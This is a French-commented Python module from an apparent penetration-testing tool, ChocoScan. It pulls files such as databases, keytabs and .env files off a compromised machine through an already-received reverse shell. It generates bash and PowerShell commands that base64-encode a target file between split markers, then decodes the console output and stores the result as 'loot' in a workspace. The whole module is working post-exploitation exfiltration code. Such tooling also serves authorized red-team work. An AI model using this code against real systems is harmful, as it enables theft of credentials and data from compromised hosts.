"""
Rapatrier un fichier de la cible **à travers la console du shell reçu**.

Jusqu'ici, sortir un fichier d'une machine compromise (une base `langflow.db`, un keytab,
un `.env` binaire) obligeait à quitter ChocoScan : monter un serveur à part, un `nc`, un
`scp`. Ici, le fichier revient par le shell qu'on a déjà : la cible encode le fichier en
base64 sur sa sortie standard, entre deux marqueurs, et ChocoScan décode ce qui est passé
dans la console puis le range dans le workspace (`loot/`).

Avantages : aucun port à ouvrir, aucun outil à installer sur la cible (`base64` suffit, ou
PowerShell sous Windows), et ça marche même depuis un shell sans réseau sortant.
Limite assumée : la base64 fait +33 % et transite à la vitesse de la console, donc c'est
fait pour des fichiers de quelques Mo (`MAX_FILE`), pas pour une image disque.

Les marqueurs sont écrits en deux morceaux dans la commande (`'CHOCO' + 'LOOT…'`) pour que
la ligne de commande **renvoyée en écho par le shell** ne soit pas prise pour un bloc à
décoder : seul ce que la cible imprime vraiment porte le marqueur entier.
"""

from __future__ import annotations

import base64
import binascii
import io
import os
import re
import shutil
from pathlib import Path

from chocoscan.jobs import strip_ansi
from chocoscan.workspace import file_shown_as, shown_name

MAX_FILE = 16 * 1024 * 1024         # fichier décodé : au-delà, la console n'est pas le bon canal
MAX_UPLOAD = 300 * 1024 * 1024      # fichier déposé depuis le navigateur
MAX_TEXT = 64 * 1024 * 1024         # texte de console analysé d'un coup
MAX_PATH = 1024

START = "CHOCOLOOT-START"
END = "CHOCOLOOT-END"
# Bloc complet : marqueur de début (avec le nom), contenu, marqueur de fin.
_BLOCK = re.compile(rf"{START}:([^\r\n]{{1,260}}?)[^\S\r\n]*[\r\n](.*?){END}", re.S)
_B64_ONLY = re.compile(rb"[^A-Za-z0-9+/=]")


def safe_name(path: str) -> str:
    """Nom de fichier sûr tiré d'un chemin de la cible (jamais de remontée de dossier)."""
    name = re.split(r"[\\/]", str(path or "").strip())[-1].strip()
    name = re.sub(r"[^A-Za-z0-9._-]", "_", name).lstrip(".")[:120]
    return name or "fichier"


def check_path(remote_path: str) -> str:
    """Valide le chemin distant avant de le mettre dans une commande shell."""
    p = str(remote_path or "").strip()
    if not p:
        raise ValueError("Indique le chemin du fichier sur la cible")
    if len(p) > MAX_PATH:
        raise ValueError("Chemin trop long")
    if any(c in p for c in "\r\n\x00"):
        raise ValueError("Caractère interdit dans le chemin")
    if "'" in p:
        # Le chemin part entre apostrophes : une apostrophe casserait la commande
        raise ValueError("Apostrophe non gérée dans le chemin : renomme ou copie le fichier d'abord")
    return p


def grab_command(remote_path: str, os_name: str = "linux") -> dict:
    """Commande à lancer dans le shell reçu pour faire revenir le fichier par la console.

    Renvoie `{path, name, cmd}`. La commande ne fait que **lire** le fichier : elle
    l'encode en base64 sur la sortie standard, entre deux marqueurs que `extract` retrouve.
    """
    p = check_path(remote_path)
    name = safe_name(p)
    if str(os_name).lower().startswith("win"):
        # PowerShell : lecture binaire, base64 d'un bloc, marqueurs en deux morceaux
        cmd = (f"Write-Output ('CHOCO'+'{START[5:]}:{name}'); "
               f"[Convert]::ToBase64String([IO.File]::ReadAllBytes('{p}')); "
               f"Write-Output ('CHOCO'+'{END[5:]}')")
    else:
        # sh/bash : base64 -w0 si dispo (GNU), sinon base64 simple (BusyBox, macOS)
        cmd = (f"echo \"CHOCO\"\"{START[5:]}:{name}\"; "
               f"(base64 -w0 '{p}' 2>/dev/null || base64 '{p}'); echo; "
               f"echo \"CHOCO\"\"{END[5:]}\"")
    return {"path": p, "name": name, "cmd": cmd}


def extract(text: str, max_file: int = MAX_FILE) -> list[dict]:
    """Décode les fichiers présents dans une sortie de console.

    Pour chaque bloc entre marqueurs : `{name, data, size}` si le décodage passe,
    `{name, error}` sinon. Ne lève jamais : un bloc abîmé n'empêche pas les autres.
    """
    if not text:
        return []
    clean = strip_ansi(str(text)[:MAX_TEXT])
    out: list[dict] = []
    for m in _BLOCK.finditer(clean):
        name = safe_name(m.group(1))
        # On ne garde que l'alphabet base64 : retire sauts de ligne, \r, et le bruit
        # éventuel du prompt collé au bloc.
        raw = _B64_ONLY.sub(b"", m.group(2).encode("utf-8", "replace"))
        raw = raw.rstrip(b"=")
        if not raw:
            out.append({"name": name, "error": "bloc vide : le fichier n'existe pas ou n'est pas lisible"})
            continue
        if len(raw) // 4 * 3 > max_file:
            out.append({"name": name, "error": f"trop gros pour la console (max {max_file // (1024 * 1024)} Mo)"})
            continue
        raw += b"=" * (-len(raw) % 4)
        try:
            data = base64.b64decode(raw, validate=True)
        except (binascii.Error, ValueError):
            out.append({"name": name, "error": "base64 illisible : relance la commande et recopie tout le bloc"})
            continue
        out.append({"name": name, "data": data, "size": len(data)})
    return out


def loot_dir(ws) -> Path:
    d = ws.dir / "loot"
    d.mkdir(parents=True, exist_ok=True)
    return d


def _free_path(ws, name: str) -> Path:
    d = loot_dir(ws)
    base = safe_name(name)
    target = d / base
    if target.exists():
        stem, suffix = Path(base).stem, Path(base).suffix
        for i in range(2, 1000):
            target = d / f"{stem}-{i}{suffix}"
            if not target.exists():
                break
    return target


def save(ws, name: str, data: bytes) -> Path:
    """Écrit le fichier dans `loot/` du workspace, sans écraser un fichier déjà là."""
    return save_stream(ws, name, io.BytesIO(data))


def save_stream(ws, name: str, source) -> Path:
    target = _free_path(ws, name)
    with open(target, "wb") as f:
        shutil.copyfileobj(source, f)
    target.chmod(0o600)              # butin : lisible seulement par toi
    return target


def _fix_names(d: Path) -> None:
    """Renomme ce qui n'est pas en UTF-8 : « Analyser », « Casser » ou une commande copiée cherchent le nom affiché."""
    for folder, dirs, files in os.walk(d, topdown=False):
        for old in files + dirs:
            new = os.path.join(folder, shown_name(old))
            if shown_name(old) != old and not os.path.lexists(new):
                try:
                    os.rename(os.path.join(folder, old), new)
                except OSError:
                    pass


def _files(d: Path) -> list[Path]:
    """Fichiers du dossier, une fois renommés ceux dont le nom n'est pas en UTF-8."""
    def read() -> list[Path]:
        # rglob : smb-grab range les partages dans loot/smb/<partage>/…
        return [f for f in d.rglob("*") if f.is_file() and not f.is_symlink()]
    files = read()
    if any(shown_name(str(f)) != str(f) for f in files):
        _fix_names(d)
        files = read()
    return files


def readable_dir(ws) -> Path:
    """Dossier du butin, noms réparés : un nom affiché mène bien à son fichier."""
    d = loot_dir(ws)
    _files(d)
    return d


def listing(ws) -> list[dict]:
    """Fichiers déjà rapatriés dans ce workspace, le plus récent en premier."""
    d = ws.dir / "loot"
    if not d.is_dir():
        return []
    files = sorted(_files(d), key=lambda f: f.stat().st_mtime, reverse=True)
    return [{"name": shown_name(f.relative_to(d).as_posix()), "size": f.stat().st_size,
             "ts": int(f.stat().st_mtime), "path": shown_name(str(f))} for f in files]


def path_in_loot(ws, file: str) -> Path | None:
    """Chemin d'un fichier du butin, ou None s'il sort du dossier (traversée refusée)."""
    d = (ws.dir / "loot").resolve()
    try:
        f = (d / str(file or "")).resolve()
        if not f.is_relative_to(d):
            return None
        return f if f.is_file() else file_shown_as(d, str(file or ""))
    except (OSError, ValueError):              # nom trop long, octet nul…
        return None
